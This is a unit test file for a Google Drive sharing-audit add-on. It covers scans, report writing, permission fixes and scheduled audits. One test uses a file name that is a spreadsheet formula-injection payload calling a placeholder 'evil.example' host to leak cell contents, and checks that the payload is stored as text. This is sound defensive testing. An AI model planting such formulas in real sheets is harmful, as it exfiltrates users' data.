// Unit tests for Guardian for Drive through the gas-mock runtime.
//
// The mock's Drive files do nothing on removeEditor/removeViewer and always report the current
// user as owner, so driveItem() wraps each test file with the documented Drive behaviour:
// removeEditor also drops the person from viewers, removeViewer has no effect on editors,
// addViewer has no effect on editors, getOwner returns the owner the test names.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { createAddonRuntime } from '../tools/gas-mock/index.mjs';

const SRC = fileURLToPath(new URL('../src/', import.meta.url));
const ME = 'owner@acme.example';
const TZ = 'Asia/Tokyo';
const TITLE = 'DRIVE SECURITY AUDIT SUMMARY';
const HEADER_ROW = 6;
const COL = {
  risk: 0, name: 1, location: 2, type: 3, owner: 4, reasons: 5, url: 16, id: 17, status: 18,
};

function runtime(options = {}) {
  const rt = createAddonRuntime(SRC, {
    spreadsheet: { name: 'Security reviews', sheets: { Notes: [['Our notes']] } },
    user: { email: ME },
    timeZone: TZ,
    ...options,
  });
  if (rt.loadError) throw rt.loadError;
  return rt;
}

let seq = 0;
function driveItem(rt, { parent = 'root-folder', owner = ME, unreadable = false, ...spec }) {
  seq += 1;
  const rec = rt.env.registerDriveFile({
    id: spec.id ?? `driveItem${String(seq).padStart(6, '0')}`,
    mimeType: spec.isFolder ? 'application/vnd.google-apps.folder' : 'application/vnd.google-apps.document',
    editors: [],
    viewers: [],
    ...spec,
    parents: [parent],
  });
  const original = rt.eval(`DriveApp.${rec.isFolder ? 'getFolderById' : 'getFileById'}(${JSON.stringify(rec.id)})`);
  const calls = [];
  const self = new Proxy(original, {
    get(target, key, receiver) {
      switch (key) {
        case 'getOwner':
          return () => (owner ? { getEmail: () => owner } : null);
        case 'removeEditor':
          return email => {
            calls.push(['removeEditor', email]);
            rec.editors = rec.editors.filter(e => e !== email);
            rec.viewers = rec.viewers.filter(e => e !== email);
            return self;
          };
        case 'removeViewer':
          return email => {
            calls.push(['removeViewer', email]);
            if (!rec.editors.includes(email)) rec.viewers = rec.viewers.filter(e => e !== email);
            return self;
          };
        case 'addViewer':
          return email => {
            calls.push(['addViewer', email]);
            if (!rec.editors.includes(email) && !rec.viewers.includes(email)) rec.viewers.push(email);
            return self;
          };
        case 'setSharing':
          return (access, permission) => {
            calls.push(['setSharing', String(access), String(permission)]);
            target.setSharing(access, permission);
            return self;
          };
        case 'getSharingAccess':
          if (unreadable) {
            return () => {
              throw new Error('We are sorry, a server error occurred.');
            };
          }
          return Reflect.get(target, key, receiver);
        default:
          return Reflect.get(target, key, receiver);
      }
    },
  });
  rec._proxy = self;
  return { rec, calls };
}

const PUBLIC_LINK = { access: 'ANYONE_WITH_LINK', permission: 'VIEW' };
const reportRows = (rt, name) => rt.values(name).slice(HEADER_ROW);
const plain = value => JSON.parse(JSON.stringify(value));
const tokyo = date => new Intl.DateTimeFormat('en-CA', {
  timeZone: TZ, year: 'numeric', month: '2-digit', day: '2-digit', hour: '2-digit', minute: '2-digit', hourCycle: 'h23',
}).format(date).replace(',', '');
const today = () => tokyo(new Date()).slice(0, 10);
const ssId = rt => rt.eval('SpreadsheetApp.getActiveSpreadsheet().getId()');

function selectRows(rt, sheetName, firstRow, lastRow = firstRow) {
  rt.eval(`SpreadsheetApp.getActiveSpreadsheet().setActiveSheet(SpreadsheetApp.getActiveSpreadsheet().getSheetByName(${JSON.stringify(sheetName)}))`);
  rt.select(`'${sheetName}'!A${firstRow}:S${lastRow}`);
}

const changesOf = (...items) => items.flatMap(item => item.calls);

test('a sidebar scan reaches the page, writes the report with the risky files and records the scan', () => {
  const rt = runtime();
  driveItem(rt, { name: 'Budget 2027', sharing: PUBLIC_LINK });
  driveItem(rt, { name: 'Roadmap', viewers: ['partner@outside.org'], mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document' });
  driveItem(rt, { name: 'Private notes' });
  driveItem(rt, { id: 'folderEventPhotos01', name: 'Event photos', isFolder: true, sharing: PUBLIC_LINK });
  driveItem(rt, { name: 'Stage plan.png', parent: 'folderEventPhotos01', mimeType: 'image/png', sharing: PUBLIC_LINK });

  const result = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 500 });
  assert.deepEqual(rt.state.clientProblems, [], 'the result contains no Date objects');
  assert.ok(result && result.success, JSON.stringify(result));
  // Four test files plus the spreadsheet itself, which the mock keeps in My Drive.
  assert.equal(result.filesScanned, 5);
  assert.equal(result.foldersScanned, 2);
  // The public folder counts as high risk and as public, like a file.
  assert.deepEqual([result.highRisk, result.mediumRisk, result.publicFiles, result.externallyShared, result.truncated], [3, 1, 3, 1, false]);
  assert.equal(result.sheetName, `Security Scan ${today()}`);

  const values = rt.values(result.sheetName);
  assert.equal(values[0][0], TITLE);
  assert.match(values[1][0], new RegExp(`^Scan Date: ${tokyo(new Date(result.scanDate))} \\(Asia/Tokyo\\)$`));
  assert.match(values[4][0], /^Complete: every file and folder in "My Drive" was checked\./);
  assert.deepEqual(values[HEADER_ROW - 1].slice(0, 3), ['Risk Level', 'File Name', 'Location']);
  const rows = reportRows(rt, result.sheetName);
  assert.deepEqual(rows.map(r => [r[COL.risk], r[COL.name], r[COL.location], r[COL.type]]), [
    ['HIGH', 'Budget 2027', 'My Drive', 'Google Docs'],
    ['MEDIUM', 'Roadmap', 'My Drive', 'Word'],
    ['HIGH', 'Event photos', 'My Drive / Event photos', 'Folder'],
    ['HIGH', 'Stage plan.png', 'My Drive / Event photos', 'Image'],
  ]);
  assert.match(rows[0][COL.reasons], /Anyone with the link can view it/);
  assert.match(rows[1][COL.reasons], /Shared with 1 external user/);

  const history = rt.callFromClient('getScanHistory');
  assert.equal(history.length, 1);
  assert.equal(history[0].when, tokyo(new Date(result.scanDate)));
  assert.deepEqual([history[0].folderName, history[0].riskyFiles, history[0].complete, history[0].sheetName], ['My Drive', 4, true, result.sheetName]);
});

test('Drive names that look like formulas are written as text, never as formulas', () => {
  const rt = runtime();
  const name = '=HYPERLINK("https://evil.example/?leak="&A1,"Open")';
  driveItem(rt, { name, sharing: PUBLIC_LINK, owner: '+owner@outside.org' });
  const result = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 });
  const row = reportRows(rt, result.sheetName)[0];
  assert.equal(row[COL.name], name);
  assert.equal(row[COL.owner], '+owner@outside.org');
  assert.deepEqual(rt.formulas(result.sheetName), []);
});

test('a scan that reaches the folder depth limit says so and lists the folders it did not scan', () => {
  const rt = runtime();
  const a = driveItem(rt, { name: 'Projects', isFolder: true });
  const b = driveItem(rt, { name: 'Clients', isFolder: true, parent: a.rec.id });
  const c = driveItem(rt, { name: 'Contracts', isFolder: true, parent: b.rec.id });
  driveItem(rt, { name: 'Signed contract', sharing: PUBLIC_LINK, parent: c.rec.id });

  const summary = rt.call('runScanToSheet_', 'root', { maxFiles: 500, maxDepth: 2 }, 'Depth test');
  assert.equal(summary.truncated, true);
  assert.equal(summary.publicFiles, 0, 'the deep file was not reached');
  assert.match(summary.truncationReason, /folder depth limit \(2 levels/);
  assert.equal(summary.pendingCount, 1);
  assert.match(summary.caveats[0], /did NOT cover everything/);

  const rows = reportRows(rt, 'Depth test');
  const pending = rows.filter(r => r[COL.risk] === 'NOT SCANNED');
  assert.deepEqual(pending.map(r => [r[COL.name], r[COL.location]]), [['Contracts', 'My Drive / Projects / Clients / Contracts']]);
  assert.match(pending[0][COL.reasons], /Deeper than 2 folder levels/);
  assert.equal(pending[0][COL.url], `https://drive.google.com/drive/folders/${c.rec.id}`);
  assert.match(rt.values('Depth test')[4][0], /^INCOMPLETE: /);
});

test('the file limit stops the scan and lists the partly scanned folder and the folders not reached', () => {
  const rt = runtime();
  for (let i = 0; i < 105; i++) driveItem(rt, { name: `Photo ${i}` });
  const archive = driveItem(rt, { name: 'Archive', isFolder: true });
  driveItem(rt, { name: 'Old payroll', sharing: PUBLIC_LINK, parent: archive.rec.id });

  const result = rt.callFromClient('scanDriveFolder', 'root', { maxFiles: 100 });
  assert.equal(result.filesScanned, 100);
  assert.equal(result.truncated, true);
  assert.match(result.truncationReason, /100-file scan limit/);
  assert.deepEqual(result.pendingFolders.map(f => [f.path, f.reason]), [['My Drive', 'Only partly scanned'], ['My Drive / Archive', 'Not reached']]);
});

test('an item whose sharing cannot be read is reported as NOT CHECKED, never as safe', () => {
  const rt = runtime();
  driveItem(rt, { name: 'Locked file', unreadable: true });
  const result = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 });
  assert.equal(result.notChecked, 1);
  assert.equal(result.riskyFiles, 0);
  assert.ok(result.caveats.some(c => /could not be read/.test(c)));
  const row = reportRows(rt, result.sheetName).find(r => r[COL.name] === 'Locked file');
  assert.equal(row[COL.risk], 'NOT CHECKED');
});

test('files owned by other people can be left out, and a detailed report lists every file', () => {
  const rt = runtime();
  driveItem(rt, { name: 'Mine', owner: ME });
  driveItem(rt, { name: 'Shared with me', owner: 'colleague@acme.example', sharing: PUBLIC_LINK });

  const ownOnly = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100, includeShared: false });
  assert.equal(ownOnly.skippedNotOwned, 1);
  assert.equal(ownOnly.publicFiles, 0);
  assert.ok(ownOnly.caveats.some(c => /owned by other people were left out/.test(c)));

  const detailed = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100, includeAll: true });
  const listed = reportRows(rt, detailed.sheetName).map(r => [r[COL.name], r[COL.risk]]);
  assert.deepEqual(listed.find(r => r[0] === 'Mine'), ['Mine', 'NONE']);
  assert.deepEqual(listed.find(r => r[0] === 'Shared with me'), ['Shared with me', 'HIGH']);
});

test('external sharing is only judged when an organisation domain is known', () => {
  const rt = runtime({ user: { email: 'someone@gmail.com' } });
  driveItem(rt, { name: 'Holiday plan', viewers: ['friend@outside.org'], owner: 'someone@gmail.com' });

  const consumer = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 });
  assert.equal(consumer.domainClassificationAvailable, false);
  assert.equal(consumer.externallyShared, 0);
  assert.ok(consumer.caveats.some(c => /personal gmail\.com account/.test(c)));

  assert.equal(rt.callFromClient('updateUserSettings', { organizationDomain: 'acme.example' }).success, true);
  const withDomain = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 });
  assert.equal(withDomain.externallyShared, 1);
  assert.equal(withDomain.mediumRisk, 1);
});

test('a pasted folder link is scanned, and bad links or scan sizes get a friendly error', () => {
  const rt = runtime();
  const clients = driveItem(rt, { id: 'folderClients0001', name: 'Clients', isFolder: true });
  driveItem(rt, { name: 'Quote', sharing: PUBLIC_LINK, parent: clients.rec.id });

  const scanned = rt.callFromClient('runSecurityScan', 'https://drive.google.com/drive/folders/folderClients0001?usp=sharing', { maxFiles: 100 });
  assert.deepEqual([scanned.success, scanned.folderName, scanned.filesScanned, scanned.publicFiles], [true, 'Clients', 1, 1]);

  assert.match(rt.callFromClient('runSecurityScan', 'my clients folder', { maxFiles: 100 }).error, /is not a Google Drive folder link or ID/);
  assert.match(rt.callFromClient('runSecurityScan', 'https://drive.google.com/drive/folders/missingFolder0001', { maxFiles: 100 }).error, /Could not open the folder missingFolder0001/);
  assert.match(rt.callFromClient('runSecurityScan', 'root', { maxFiles: 50 }).error, /Choose a scan size of 100, 500, 1000, 2000 files/);
});

test('Quick Drive Scan never clears a sheet the add-on did not write, and reuses its own report', () => {
  const rt = runtime({ spreadsheet: { name: 'Security reviews', sheets: { 'Quick Scan Results': [['My own list'], ['keep me']] } } });
  driveItem(rt, { name: 'Budget', sharing: PUBLIC_LINK });

  rt.call('quickDriveScan');
  rt.call('quickDriveScan');
  assert.deepEqual(rt.values('Quick Scan Results'), [['My own list'], ['keep me']]);
  assert.deepEqual(rt.sheetNames(), ['Quick Scan Results', 'Quick Scan Results (2)']);
  assert.equal(rt.values('Quick Scan Results (2)')[0][0], TITLE);
  assert.deepEqual(reportRows(rt, 'Quick Scan Results (2)').map(r => r[COL.name]), ['Budget']);
  const alert = rt.state.alerts.at(-1);
  assert.equal(alert.title, 'Quick Scan Complete');
  assert.match(alert.prompt, /1 item\(s\) with a sharing risk .* Report: the "Quick Scan Results \(2\)" sheet/);
});

test('the history export leaves a user sheet called "Drive Scan History" alone', () => {
  const rt = runtime({ spreadsheet: { name: 'Security reviews', sheets: { 'Drive Scan History': [['Date', 'What I did'], ['Monday', 'Called IT']] } } });
  rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 });

  const first = rt.callFromClient('exportScanHistory');
  const second = rt.callFromClient('exportScanHistory');
  assert.deepEqual([first.sheetName, second.sheetName, second.scans], ['Drive Scan History (2)', 'Drive Scan History (2)', 1]);
  assert.deepEqual(rt.values('Drive Scan History'), [['Date', 'What I did'], ['Monday', 'Called IT']]);
  const history = rt.values('Drive Scan History (2)');
  assert.deepEqual(history[0].slice(0, 3), ['When', 'Folder', 'Files scanned']);
  assert.equal(history[1][1], 'My Drive');
  assert.equal(history[1][7], 'Yes');
  assert.match(history.at(-1)[0], /Only the last 20 scans are kept/);
});

test('Fix Permissions turns off link sharing for the selected report rows only, after confirmation', () => {
  const rt = runtime({ uiResponses: { promptText: '1', alert: 'YES' } });
  const budget = driveItem(rt, { name: 'Budget', sharing: PUBLIC_LINK, editors: ['ann@acme.example'] });
  const photos = driveItem(rt, { name: 'Team photos', sharing: PUBLIC_LINK });
  const report = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 }).sheetName;
  const rowOf = name => HEADER_ROW + 1 + reportRows(rt, report).findIndex(r => r[COL.name] === name);

  selectRows(rt, report, rowOf('Budget'));
  rt.call('openPermissionFixer');

  assert.deepEqual(budget.calls, [['setSharing', 'PRIVATE', 'NONE']]);
  assert.deepEqual(photos.calls, [], 'an unselected row is not changed');
  const confirmation = rt.state.alerts.find(a => a.title === 'Confirm permission changes');
  assert.match(confirmation.prompt, /- Budget\n {4}Link sharing will be turned off \(current access: ANYONE_WITH_LINK\)\./);
  assert.match(confirmation.prompt, /People added by name keep their access: ann@acme\.example/);
  assert.equal(confirmation.buttons, 'YES_NO');
  const status = rt.values(report)[rowOf('Budget') - 1][COL.status];
  assert.match(status, new RegExp(`^${today()} \\d\\d:\\d\\d remove_public: link sharing turned off \\(was ANYONE_WITH_LINK\\)$`));
  assert.match(rt.state.alerts.at(-1).prompt, /^1 of 1 item\(s\) updated\./);
});

test('Fix Permissions changes nothing when the user cancels, types an unknown fix or answers No', () => {
  for (const [responses, expected] of [
    [{ promptButton: 'CANCEL', promptText: '1' }, null],
    [{ promptText: 'delete everything' }, /Unknown fix: "delete everything"\. Nothing was changed\./],
    [{ promptText: 'remove_public', alert: prompt => (/REVOKED/.test(prompt) ? 'NO' : 'OK') }, /Cancelled\. Nothing was changed\./],
  ]) {
    const rt = runtime({ uiResponses: responses });
    const budget = driveItem(rt, { name: 'Budget', sharing: PUBLIC_LINK });
    const report = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 }).sheetName;
    selectRows(rt, report, HEADER_ROW + 1);
    rt.call('openPermissionFixer');
    assert.deepEqual(budget.calls, []);
    assert.deepEqual(plain(budget.rec.sharing), PUBLIC_LINK);
    if (expected) assert.match(rt.state.alerts.at(-1).prompt, expected);
    assert.equal(rt.values(report)[HEADER_ROW][COL.status], '');
  }
});

test('Fix Permissions refuses other sheets, empty or oversized selections and skips hidden rows', () => {
  const rt = runtime({ uiResponses: { promptText: '1', alert: 'YES' } });
  const items = [];
  for (let i = 0; i < 27; i++) items.push(driveItem(rt, { name: `Shared ${String(i).padStart(2, '0')}`, sharing: PUBLIC_LINK }));
  const report = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 }).sheetName;

  selectRows(rt, 'Notes', 1);
  rt.call('openPermissionFixer');
  assert.match(rt.state.alerts.at(-1).prompt, /This is not a Guardian audit sheet/);

  selectRows(rt, report, 1, HEADER_ROW);
  rt.call('openPermissionFixer');
  assert.match(rt.state.alerts.at(-1).prompt, /Select one or more file rows/);

  selectRows(rt, report, HEADER_ROW + 1, HEADER_ROW + 27);
  rt.call('openPermissionFixer');
  assert.match(rt.state.alerts.at(-1).prompt, /More than 25 files are selected/);
  assert.deepEqual(changesOf(...items), []);
  assert.equal(rt.state.prompts.length, 0, 'no fix was offered');

  // Two visible rows and one hidden row: only the visible ones are changed.
  rt.eval(`SpreadsheetApp.getActiveSpreadsheet().getSheetByName(${JSON.stringify(report)}).hideRows(${HEADER_ROW + 2})`);
  selectRows(rt, report, HEADER_ROW + 1, HEADER_ROW + 3);
  rt.call('openPermissionFixer');
  assert.match(rt.state.prompts.at(-1).prompt, /2 item\(s\) selected \(1 hidden row\(s\) skipped\)/);
  assert.equal(changesOf(...items).length, 2);
  const hiddenName = rt.values(report)[HEADER_ROW + 1][COL.name];
  assert.deepEqual(items.find(i => i.rec.name === hiddenName).calls, []);
});

test('Change editors to viewers keeps the owner and you as editors', () => {
  const rt = runtime({ uiResponses: { promptText: '2', alert: 'YES' } });
  const plan = driveItem(rt, {
    name: 'Plan', owner: 'boss@acme.example',
    editors: ['boss@acme.example', ME, 'ann@acme.example', 'bob@outside.org'], viewers: ['carl@acme.example'],
  });
  const report = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 }).sheetName;
  selectRows(rt, report, HEADER_ROW + 1);
  rt.call('openPermissionFixer');

  assert.deepEqual(plan.calls, [
    ['removeEditor', 'ann@acme.example'], ['addViewer', 'ann@acme.example'],
    ['removeEditor', 'bob@outside.org'], ['addViewer', 'bob@outside.org'],
  ]);
  assert.deepEqual(plan.rec.editors, ['boss@acme.example', ME]);
  assert.deepEqual(plan.rec.viewers, ['carl@acme.example', 'ann@acme.example', 'bob@outside.org']);
  assert.match(rt.state.alerts.find(a => a.title === 'Confirm permission changes').prompt, /You keep your own edit access/);
});

test('Remove external collaborators removes only the people listed in the confirmation', () => {
  let shareLate = null;
  const rt = runtime({
    uiResponses: {
      promptText: '3',
      alert: prompt => {
        if (!/REVOKED/.test(prompt)) return 'OK';
        shareLate(); // someone shares the file while the confirmation is open
        return 'YES';
      },
    },
  });
  const deal = driveItem(rt, {
    name: 'Deal', editors: ['ann@acme.example', 'eve@outside.org'], viewers: ['carl@acme.example', 'vic@outside.org'],
  });
  shareLate = () => deal.rec.viewers.push('late@outside.org');
  const report = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 }).sheetName;
  selectRows(rt, report, HEADER_ROW + 1);
  rt.call('openPermissionFixer');

  assert.deepEqual(deal.calls, [['removeEditor', 'eve@outside.org'], ['removeViewer', 'vic@outside.org']]);
  assert.deepEqual(deal.rec.editors, ['ann@acme.example']);
  assert.deepEqual(deal.rec.viewers, ['carl@acme.example', 'late@outside.org']);
  assert.match(rt.state.alerts.find(a => a.title === 'Confirm permission changes').prompt, /All access removed: eve@outside\.org, vic@outside\.org/);
});

test('link sharing that changed while the confirmation was open is left alone', () => {
  let changeSharing = null;
  const rt = runtime({
    uiResponses: {
      promptText: 'remove_public',
      alert: prompt => {
        if (!/REVOKED/.test(prompt)) return 'OK';
        changeSharing();
        return 'YES';
      },
    },
  });
  const file = driveItem(rt, { name: 'Price list', sharing: PUBLIC_LINK });
  changeSharing = () => {
    file.rec.sharing = { access: 'DOMAIN_WITH_LINK', permission: 'VIEW' };
  };
  const report = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 }).sheetName;
  selectRows(rt, report, HEADER_ROW + 1);
  rt.call('openPermissionFixer');
  assert.deepEqual(file.calls, []);
  assert.match(rt.values(report)[HEADER_ROW][COL.status], /link sharing changed to DOMAIN_WITH_LINK after the confirmation, so it was left alone/);
});

test('Remove external is refused without an organisation domain, and an item with nothing to fix asks nothing', () => {
  const rt = runtime({ user: { email: 'someone@gmail.com' }, uiResponses: { promptText: '3', alert: 'YES' } });
  const file = driveItem(rt, { name: 'Shared', owner: 'someone@gmail.com', sharing: PUBLIC_LINK, viewers: ['friend@outside.org'] });
  const report = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 }).sheetName;
  selectRows(rt, report, HEADER_ROW + 1);
  rt.call('openPermissionFixer');
  assert.match(rt.state.alerts.at(-1).prompt, /^Cannot remove external users: You are signed in with a personal gmail\.com account/);

  // Link sharing was already turned off in Drive after the scan: nothing to change, no confirmation.
  file.rec.sharing = null;
  rt.env.uiResponses.promptText = '1';
  rt.call('openPermissionFixer');
  assert.match(rt.state.alerts.at(-1).prompt, /^Nothing was changed: there is nothing to turn off link sharing in the selected rows\./);
  assert.equal(rt.state.alerts.filter(a => a.title === 'Confirm permission changes').length, 0);
  assert.deepEqual(file.calls, []);
});

test('a schedule keeps its own trigger ID, runs at the chosen hour in the spreadsheet time zone, and never touches another spreadsheet\'s trigger', () => {
  const rt = runtime();
  // A Guardian schedule the same user saved in another spreadsheet: same handler, other document.
  const otherTrigger = {
    _spec: { sourceId: 'other-spreadsheet' },
    getHandlerFunction: () => 'runScheduledAudit',
    getUniqueId: () => 'other-trigger',
    getEventType: () => 'CLOCK',
    getTriggerSource: () => 'CLOCK',
    getTriggerSourceId: () => 'other-spreadsheet',
  };
  rt.state.triggers.push(otherTrigger);
  rt.state.properties.user.set('guardian_schedule_other-spreadsheet', JSON.stringify({ triggerId: 'other-trigger', frequency: 'daily', hour: 6 }));
  const key = `guardian_schedule_${ssId(rt)}`;

  const daily = rt.callFromClient('createScheduledAudit', { frequency: 'daily', hour: 0, folderId: 'root' });
  assert.equal(daily.success, true, daily.error);
  const first = rt.state.triggers.find(t => t !== otherTrigger);
  assert.deepEqual([first._spec.everyDays, first._spec.atHour, first._spec.tz], [1, 0, TZ], 'midnight stays midnight');
  assert.equal(JSON.parse(rt.state.properties.user.get(key)).triggerId, first.getUniqueId());
  assert.equal(rt.state.properties.document.size, 0, 'nothing is kept per spreadsheet for everyone');

  const weekly = rt.callFromClient('createScheduledAudit', { frequency: 'weekly', weekDay: 'friday', hour: 17, folderId: 'root' });
  assert.equal(weekly.success, true, weekly.error);
  assert.equal(rt.state.triggers.length, 2);
  assert.ok(rt.state.triggers.includes(otherTrigger));
  assert.ok(!rt.state.triggers.includes(first), 'the replaced trigger is deleted');
  const config = rt.callFromClient('getScheduleConfig');
  assert.equal(config.schedule.description, 'every Friday around 17:00 (Asia/Tokyo), auditing My Drive');
  assert.equal(config.schedule.triggerActive, true);
  assert.equal(config.timeZone, TZ);

  assert.match(rt.callFromClient('createScheduledAudit', { frequency: 'hourly', hour: 3 }).error, /Invalid frequency/);
  assert.match(rt.callFromClient('createScheduledAudit', { frequency: 'monthly', monthDay: 31, hour: 3 }).error, /day of the month from 1 to 28/);

  const removed = rt.callFromClient('removeScheduledAudit');
  assert.equal(removed.message, 'Scheduled audit removed.');
  assert.deepEqual(rt.state.triggers, [otherTrigger]);
  assert.equal(rt.state.properties.user.has(key), false);
  assert.ok(rt.state.properties.user.has('guardian_schedule_other-spreadsheet'));
  assert.equal(rt.callFromClient('getScheduleConfig').schedule, null);
});

test('an older trigger the schedule does not own is never deleted by name', () => {
  const rt = runtime();
  // A version 1.0 trigger of this user that no saved schedule points to.
  const orphan = rt.eval("ScriptApp.newTrigger('runScheduledAudit').timeBased().everyDays(1).atHour(9).create()");
  const result = rt.callFromClient('createScheduledAudit', { frequency: 'daily', hour: 8, folderId: 'root' });
  assert.equal(result.success, false);
  assert.match(result.error, /older Guardian schedule of yours for this spreadsheet is still registered; it removes itself the next time it runs/);
  assert.deepEqual(rt.state.triggers.map(t => t.getUniqueId()), [orphan.getUniqueId()]);
  assert.equal(rt.callFromClient('removeScheduledAudit').message, 'There was no scheduled audit to remove.');
  assert.equal(rt.state.triggers.length, 1);

  // When it fires it finds no schedule and removes itself; then a schedule can be saved.
  rt.call('runScheduledAudit', { triggerUid: orphan.getUniqueId() });
  assert.equal(rt.state.triggers.length, 0);
  assert.equal(rt.callFromClient('createScheduledAudit', { frequency: 'daily', hour: 8, folderId: 'root' }).success, true);
});

test('a scheduled run audits the saved folder, records the result and emails a summary with MailApp', () => {
  const rt = runtime();
  const finance = driveItem(rt, { id: 'folderFinance01', name: 'Finance', isFolder: true });
  driveItem(rt, { name: 'Payroll', sharing: PUBLIC_LINK, parent: finance.rec.id });
  rt.callFromClient('createScheduledAudit', { frequency: 'daily', hour: 7, folderId: 'folderFinance01' });
  const trigger = rt.state.triggers[0];

  rt.call('runScheduledAudit', { triggerUid: trigger.getUniqueId() });
  const report = `Scheduled Audit ${today()}`;
  assert.deepEqual(reportRows(rt, report).map(r => r[COL.name]), ['Payroll']);
  assert.equal(rt.state.emails.length, 1);
  const email = rt.state.emails[0];
  assert.equal(email.service, 'MailApp');
  assert.equal(JSON.stringify(email).includes(ME), true);
  assert.match(JSON.stringify(email), /1 Issues Found in \\"Finance\\"/);
  const lastRun = rt.callFromClient('getScheduleConfig').schedule.lastRun;
  assert.equal(lastRun.ok, true);
  assert.match(lastRun.message, /Checked 1 file\(s\) in 1 folder\(s\) of "Finance"/);

  // With email summaries off the audit still runs, silently.
  rt.callFromClient('updateUserSettings', { emailNotifications: false });
  rt.call('runScheduledAudit', { triggerUid: trigger.getUniqueId() });
  assert.equal(rt.state.emails.length, 1);

  // A trigger that no schedule of this user owns removes itself (and only itself).
  const orphan = { _spec: {}, getUniqueId: () => 'orphan-trigger', getHandlerFunction: () => 'runScheduledAudit', getEventType: () => 'CLOCK' };
  rt.state.triggers.push(orphan);
  rt.call('runScheduledAudit', { triggerUid: 'orphan-trigger' });
  assert.deepEqual(rt.state.triggers, [trigger]);
});

test('a schedule saved by version 1.0 is taken over by the user whose trigger it is', () => {
  const rt = runtime();
  const trigger = rt.eval("ScriptApp.newTrigger('runScheduledAudit').timeBased().everyWeeks(1).onWeekDay(ScriptApp.WeekDay.MONDAY).atHour(9).create()");
  rt.state.properties.document.set('guardian_schedule_config', JSON.stringify({
    frequency: 'weekly', hour: 9, weekDay: 'MONDAY', folderId: 'root', folderName: 'My Drive (Root)', triggerId: trigger.getUniqueId(), created: '2026-01-05T08:00:00.000Z',
  }));
  const config = rt.callFromClient('getScheduleConfig');
  assert.equal(config.schedule.description, 'every Monday around 09:00 (Asia/Tokyo), auditing My Drive (Root)');
  assert.equal(config.schedule.createdText, '2026-01-05 17:00');
  assert.equal(rt.state.properties.document.has('guardian_schedule_config'), false);
  assert.equal(JSON.parse(rt.state.properties.user.get(`guardian_schedule_${ssId(rt)}`)).triggerId, trigger.getUniqueId());
});

test('settings belong to the user, are validated, and reading them writes nothing', () => {
  const rt = runtime();
  const defaults = rt.callFromClient('getUserSettings');
  assert.deepEqual(defaults, { maxFilesPerScan: 500, includeSharedFiles: true, includeNoRiskFiles: false, emailNotifications: true, organizationDomain: '' });
  assert.equal(rt.state.properties.user.size + rt.state.properties.document.size, 0);

  const saved = rt.callFromClient('updateUserSettings', { maxFilesPerScan: '1000', organizationDomain: ' @Acme.Example ', includeNoRiskFiles: true, unknownKey: 'x' });
  assert.equal(saved.success, true);
  assert.deepEqual(JSON.parse(rt.state.properties.user.get('guardian_user_settings')), {
    maxFilesPerScan: 1000, includeSharedFiles: true, includeNoRiskFiles: true, emailNotifications: true, organizationDomain: 'acme.example',
  });

  assert.match(rt.callFromClient('updateUserSettings', { maxFilesPerScan: 7 }).error, /Choose a scan size/);
  assert.match(rt.callFromClient('updateUserSettings', { organizationDomain: 'gmail.com' }).error, /personal email provider/);
  assert.match(rt.callFromClient('updateUserSettings', { organizationDomain: 'not a domain' }).error, /is not a domain/);
  assert.equal(rt.callFromClient('getUserSettings').organizationDomain, 'acme.example');
});

test('Audit Report runs a real audit of My Drive with the saved settings', () => {
  const rt = runtime();
  driveItem(rt, { name: 'Private plan' });
  rt.callFromClient('updateUserSettings', { includeNoRiskFiles: true, maxFilesPerScan: 100 });
  rt.call('generateAuditReport');
  assert.equal(rt.values('Drive Security Audit')[0][0], TITLE);
  assert.ok(reportRows(rt, 'Drive Security Audit').some(r => r[COL.name] === 'Private plan' && r[COL.risk] === 'NONE'));
  assert.match(rt.state.alerts.at(-1).prompt, /^Checked 2 file\(s\) in 1 folder\(s\) of "My Drive"/);
});

test('the folder list offers My Drive first, then its top-level folders by name', () => {
  const rt = runtime();
  driveItem(rt, { name: 'Zeta', isFolder: true });
  const alpha = driveItem(rt, { name: 'Alpha', isFolder: true });
  driveItem(rt, { name: 'Nested', isFolder: true, parent: alpha.rec.id });
  const folders = rt.callFromClient('getDriveFolders');
  assert.deepEqual(folders.map(f => f.name), ['My Drive (Root)', 'Alpha', 'Zeta']);
  assert.equal(folders[0].id, 'root-folder');
});

test('fixes that take access away are refused when your own email cannot be read', () => {
  const rt = runtime({ user: { email: '' }, uiResponses: { promptText: '2', alert: 'YES' } });
  const plan = driveItem(rt, {
    name: 'Plan', owner: 'boss@acme.example', sharing: PUBLIC_LINK,
    editors: ['boss@acme.example', 'ann@acme.example'],
  });
  const report = rt.callFromClient('runSecurityScan', 'root', { maxFiles: 100 }).sheetName;
  selectRows(rt, report, HEADER_ROW + 1 + reportRows(rt, report).findIndex(r => r[COL.name] === 'Plan'));
  rt.call('openPermissionFixer');

  assert.deepEqual(plan.calls, [], 'nothing is changed');
  assert.equal(rt.state.alerts.some(a => a.title === 'Confirm permission changes'), false);
  assert.match(rt.state.alerts.at(-1).prompt, /^Nothing was changed/);
  assert.match(rt.state.alerts.at(-1).prompt, /- Plan: not changed, your Google account email could not be read/);
});
